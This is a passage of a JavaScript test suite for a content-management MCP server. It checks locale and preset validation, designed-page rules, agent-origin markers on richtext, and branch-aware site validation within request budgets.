    assert.equal((await translationCall("create_translation",translationArgs())).result.isError,true);
    assert.equal(gh.files.has("content/pages/es/about.md"),false);
  }
});

test("translation refuses hostile locale declarations even if marked enabled", async () => {
  translationFixture({"data/site.json":JSON.stringify({defaultLocale:"en",locales:[{code:"en"},{code:"../bad"}]})});
  assert.equal((await translationCall("create_translation",{...translationArgs(),target_locale:"../bad"})).result.isError,true);
});

// ---------------------------------------------------------------------------
// Designed pages over MCP: content writes enforce check:site's page-content rules
// (validate_site has no content inventory), and richtext slots carry agent origin.
// ---------------------------------------------------------------------------
const ABOUT_FIELDS = JSON.stringify({ name: "about", fields: [
  { name: "heading", label: "Heading", widget: "string" }, { name: "intro", label: "Intro", widget: "richtext" }] });
const designedSite = (extra = {}) => ({
  "data/schema.json": SCHEMA,
  "templates/about/template.html": "<h1>{{ heading }}</h1>{{{ intro }}}",
  "templates/about/fields.json": ABOUT_FIELDS,
  "templates/event/template.html": "<h1>{{ title }}</h1>{{{ body }}}",
  "templates/event/fields.json": JSON.stringify({ name: "event", body: true, fields: [{ name: "title", label: "Title", widget: "string" }] }),
  ...extra,
});

test("create_content refuses a page preset whose template has a free body, and writes nothing", async () => {
  const gh = fakeGitHub(designedSite());
  const before = gh.files.size;
  const r = await callRaw("create_content", { collection: "pages", title: "Launch", locale: "en", frontmatter: { preset: "event", slots: { title: "x" } } });
  assert.ok(isError(r)); assert.match(errText(r), /page-body/);
  assert.equal(gh.files.size, before);
});

test("update_content refuses moving a page onto a body:true template", async () => {
  const gh = fakeGitHub(designedSite({ "content/pages/en/a.md": "---\ntitle: A\n---\n\n<p>Body</p>\n" }));
  const r = await callRaw("update_content", { path: "content/pages/en/a.md", frontmatter: { preset: "event" } });
  assert.ok(isError(r)); assert.match(errText(r), /page-body/);
  assert.doesNotMatch(gh.files.get("content/pages/en/a.md"), /preset/);
});

test("page-content rules from check:site apply to MCP writes", async () => {
  fakeGitHub(designedSite());
  for (const [frontmatter, code] of [
    [{ preset: "missing" }, /content-template-missing/],
    [{ preset: "../x" }, /invalid-preset/],
    [{ preset: "about", slots: { heading: "H", nope: "x" } }, /undeclared-content-field/],
    [{ preset: "about", slots: "text" }, /invalid-slots/],
  ]) {
    const r = await callRaw("create_content", { collection: "pages", title: `T ${code}`, locale: "en", frontmatter });
    assert.ok(isError(r), String(code)); assert.match(errText(r), code);
  }
});

test("body_html on a designed page is refused", async () => {
  const gh = fakeGitHub(designedSite({ "content/pages/en/about.md": "---\ntitle: About\npreset: about\nslots:\n  heading: H\n---\n" }));
  const created = await callRaw("create_content", { collection: "pages", title: "New", locale: "en", frontmatter: { preset: "about" }, body_html: "<p>x</p>" });
  assert.ok(isError(created)); assert.match(errText(created), /designed page/);
  const updated = await callRaw("update_content", { path: "content/pages/en/about.md", body_html: "<p>hidden</p>" });
  assert.ok(isError(updated)); assert.match(errText(updated), /designed page/);
  assert.doesNotMatch(gh.files.get("content/pages/en/about.md"), /hidden/);
});

test("an MCP write to a richtext slot marks the added text and keeps existing markers", async () => {
  fakeGitHub(designedSite({ "content/pages/en/about.md": "---\ntitle: About\npreset: about\nslots:\n  heading: H\n  intro: '<p>Human text. <span data-lanza-origin=\"agent\">Old agent</span></p>'\n---\n" }));
  await callData("update_content", { path: "content/pages/en/about.md", frontmatter: { slots: { intro: '<p>Human text. <span data-lanza-origin="agent">Old agent</span> New words</p>' } } });
  const { frontmatter } = await callData("read_content", { path: "content/pages/en/about.md" });
  // Human text stays unmarked; the old marker survives and the added words are marked.
  assert.match(frontmatter.slots.intro, /^<p>Human text\. <span data-lanza-origin="agent">/);
  assert.match(frontmatter.slots.intro, /<span data-lanza-origin="agent">(<span data-lanza-origin="agent">)?Old agent/);
  assert.match(frontmatter.slots.intro, /<span data-lanza-origin="agent">\s*New words<\/span>/);
  assert.ok(!Object.hasOwn(frontmatter.lanzaProvenance?.fields ?? {}, "slots.intro"), "richtext origin lives in the HTML, not a plain-field record");
  const created = await callData("create_content", { collection: "pages", title: "Story", locale: "en", frontmatter: { preset: "about", slots: { heading: "S", intro: "<p>All agent</p>" } } });
  const story = await callData("read_content", { path: created.created });
  assert.equal(story.frontmatter.slots.intro, '<p><span data-lanza-origin="agent">All agent</span></p>');
});

// R1: a legacy lanzaProvenance record on a richtext path is migrated into inline
// markers, never silently dropped.
const page = (data) => `---\n${JSON.stringify(data)}\n---\n`;
const agentText = (html) => [...html.matchAll(/<span data-lanza-origin="agent">([^<]*)<\/span>/g)].map((m) => m[1]).join("|");
const legacy = (intro, recorded) => page({ title: "About", preset: "about", slots: { heading: "H", intro },
  lanzaProvenance: { version: 1, fields: { "slots.intro": { origin: "agent", text: recorded } } } });

test("an unrelated update keeps a legacy-attributed richtext field's agent origin", async () => {
  fakeGitHub(designedSite({ "content/pages/en/about.md": legacy("<p>Agent original</p>", "<p>Agent original</p>") }));
  await callData("update_content", { path: "content/pages/en/about.md", frontmatter: { title: "About us" } });
  const { frontmatter } = await callData("read_content", { path: "content/pages/en/about.md" });
  assert.equal(frontmatter.slots.intro, '<p><span data-lanza-origin="agent">Agent original</span></p>');
  assert.ok(!Object.hasOwn(frontmatter.lanzaProvenance.fields, "slots.intro"));
});

test("editing a legacy-attributed richtext field keeps recorded agent words and human edits apart", async () => {
  fakeGitHub(designedSite({ "content/pages/en/about.md": legacy("<p>Agent original human words</p>", "<p>Agent original words</p>") }));
  await callData("update_content", { path: "content/pages/en/about.md", frontmatter: { slots: { intro: "<p>Agent original human words. More from the agent.</p>" } } });
  const { frontmatter } = await callData("read_content", { path: "content/pages/en/about.md" });
  const marked = agentText(frontmatter.slots.intro);
  assert.match(marked, /Agent original/); assert.match(marked, /More from the agent/);
  assert.doesNotMatch(marked, /human/);
  assert.match(frontmatter.slots.intro, /human/);
});

test("a plain field migrated to richtext carries its recorded agent origin inline", async () => {
  fakeGitHub(designedSite({ "content/pages/en/about.md": legacy("Plain agent text", "Plain agent text") }));
  await callData("update_content", { path: "content/pages/en/about.md", frontmatter: { title: "Renamed" } });
  const { frontmatter } = await callData("read_content", { path: "content/pages/en/about.md" });
  assert.equal(agentText(frontmatter.slots.intro), "Plain agent text");
});

// R2: a template write cannot quietly put a free body on a template that pages use.
const mixedUse = (extra = {}) => ({
  "data/schema.json": JSON.stringify([...JSON.parse(SCHEMA), { kind: "folder", name: "events", folder: "content/events", body: "rich",
    fields: [{ name: "title", widget: "string" }], route: { base: "events", template: "event" } }]),
  "templates/event/template.html": "<h1>{{ title }}</h1>",
  "templates/event/fields.json": JSON.stringify({ name: "event", fields: [{ name: "title", label: "Title", widget: "string" }] }),
  "content/events/launch.md": page({ title: "Launch" }),
  "content/pages/en/launch.md": page({ title: "Launch page", preset: "event", slots: { title: "x" } }),
  ...extra,
});

test("valid site -> detail template gains body:true -> refused because a page uses it; validate_site stays clean", async () => {
  const gh = fakeGitHub(mixedUse());
  assert.equal((await callData("validate_site")).ok, true);
  const r = await callRaw("write_template", { name: "event", position: "detail", template_html: "<h1>{{ title }}</h1>{{{ body }}}",
    fields: { body: true, fields: [{ name: "title", label: "Title", widget: "string" }] } });
  assert.ok(isError(r)); assert.match(errText(r), /page-body/); assert.match(errText(r), /content\/pages\/en\/launch\.md/);
  assert.doesNotMatch(gh.files.get("templates/event/fields.json"), /"body"/);
  assert.equal((await callData("validate_site")).ok, true);
});

test("validate_site reports an existing page using a body:true detail template", async () => {
  fakeGitHub(mixedUse({
    "templates/event/template.html": "<h1>{{ title }}</h1>{{{ body }}}",
    "templates/event/fields.json": JSON.stringify({ name: "event", body: true, fields: [{ name: "title", label: "Title", widget: "string" }] }),
  }));
  const r = await callData("validate_site");
  assert.equal(r.ok, false);
  assert.ok(r.problems.some((p) => p.code === "page-body"), JSON.stringify(r.problems));
});

test("when pages exceed the lookup budget, validation says it is incomplete instead of clean", async () => {
  const many = Object.fromEntries(Array.from({ length: 40 }, (_, i) => [`content/pages/en/p${i}.md`, page({ title: `P${i}` })]));
  fakeGitHub(mixedUse({ ...many, "content/pages/en/launch.md": page({ title: "Plain page" }) }));
  const r = await callData("validate_site");
  assert.equal(r.ok, false); assert.equal(r.complete, false);
  assert.match(r.note, /check:site/);
  const w = await callData("write_template", { name: "event", position: "detail", template_html: "<h1>{{ title }}</h1>{{{ body }}}",
    fields: { body: true, fields: [{ name: "title", label: "Title", widget: "string" }] } });
  assert.equal(w.pageUseChecked, false); assert.match(w.warning, /check:site/);
});

// N1: the page scan reads ONE branch. N2: it has a total request budget.
const bodyEvent = {
  "templates/event/template.html": "<h1>{{ title }}</h1>{{{ body }}}",
  "templates/event/fields.json": JSON.stringify({ name: "event", body: true, fields: [{ name: "title", label: "Title", widget: "string" }] }),
};

test("a template deleted on staging stays missing in listings and designed-page checks", async () => {
  const main = designedSite();
  const staged = Object.fromEntries(Object.entries(main).filter(([path]) => !path.startsWith("templates/")));
  fakeGitHub(staged, { main });
  assert.deepEqual(await client().listAll("templates"), []);
  const result = await callRaw("create_content", { collection: "pages", title: "New", frontmatter: { preset: "about" } });
  assert.ok(isError(result));
  assert.match(errText(result), /content-template-missing/);
});

test("a page deleted on staging is not resurrected from main by validate_site", async () => {
  const site = mixedUse(bodyEvent);
  const staged = Object.fromEntries(Object.entries(site).filter(([k]) => !k.startsWith("content/pages/")));
  fakeGitHub(staged, { main: site });
  const r = await callData("validate_site");
  assert.equal(r.ok, true, JSON.stringify(r));
});

test("a main-only repository is scanned on main for listing and reads alike", async () => {
  fakeGitHub(mixedUse(bodyEvent), { main: mixedUse(bodyEvent), noStaging: true });
  const r = await callData("validate_site");
  assert.equal(r.ok, false);
  assert.ok(r.problems.some((p) => p.code === "page-body"), JSON.stringify(r.problems));
});

test("many language directories stay within the request budget and report incomplete", async () => {
  const pages = Object.fromEntries(Array.from({ length: 45 }, (_, i) => [`content/pages/l${i}/p.md`, page({ title: `P${i}` })]));
  const gh = fakeGitHub(mixedUse({ ...pages, "content/pages/en/launch.md": page({ title: "Plain page" }) }));
  const inner = globalThis.fetch;
  let calls = 0;
  globalThis.fetch = (...a) => { if (++calls > 50) throw new Error("subrequest ceiling exceeded"); return inner(...a); };
  const r = await callData("validate_site");
  assert.equal(r.complete, false); assert.equal(r.ok, false);
  assert.ok(calls <= 50, `validate_site used ${calls} requests`);
  calls = 0;
  const w = await callData("write_template", { name: "event", position: "detail", template_html: "<h1>{{ title }}</h1>{{{ body }}}",
    fields: { body: true, fields: [{ name: "title", label: "Title", widget: "string" }] } });
  assert.equal(w.pageUseChecked, false);
  assert.ok(calls <= 50, `write_template used ${calls} requests`);
  assert.ok(gh.requests > 0);
});
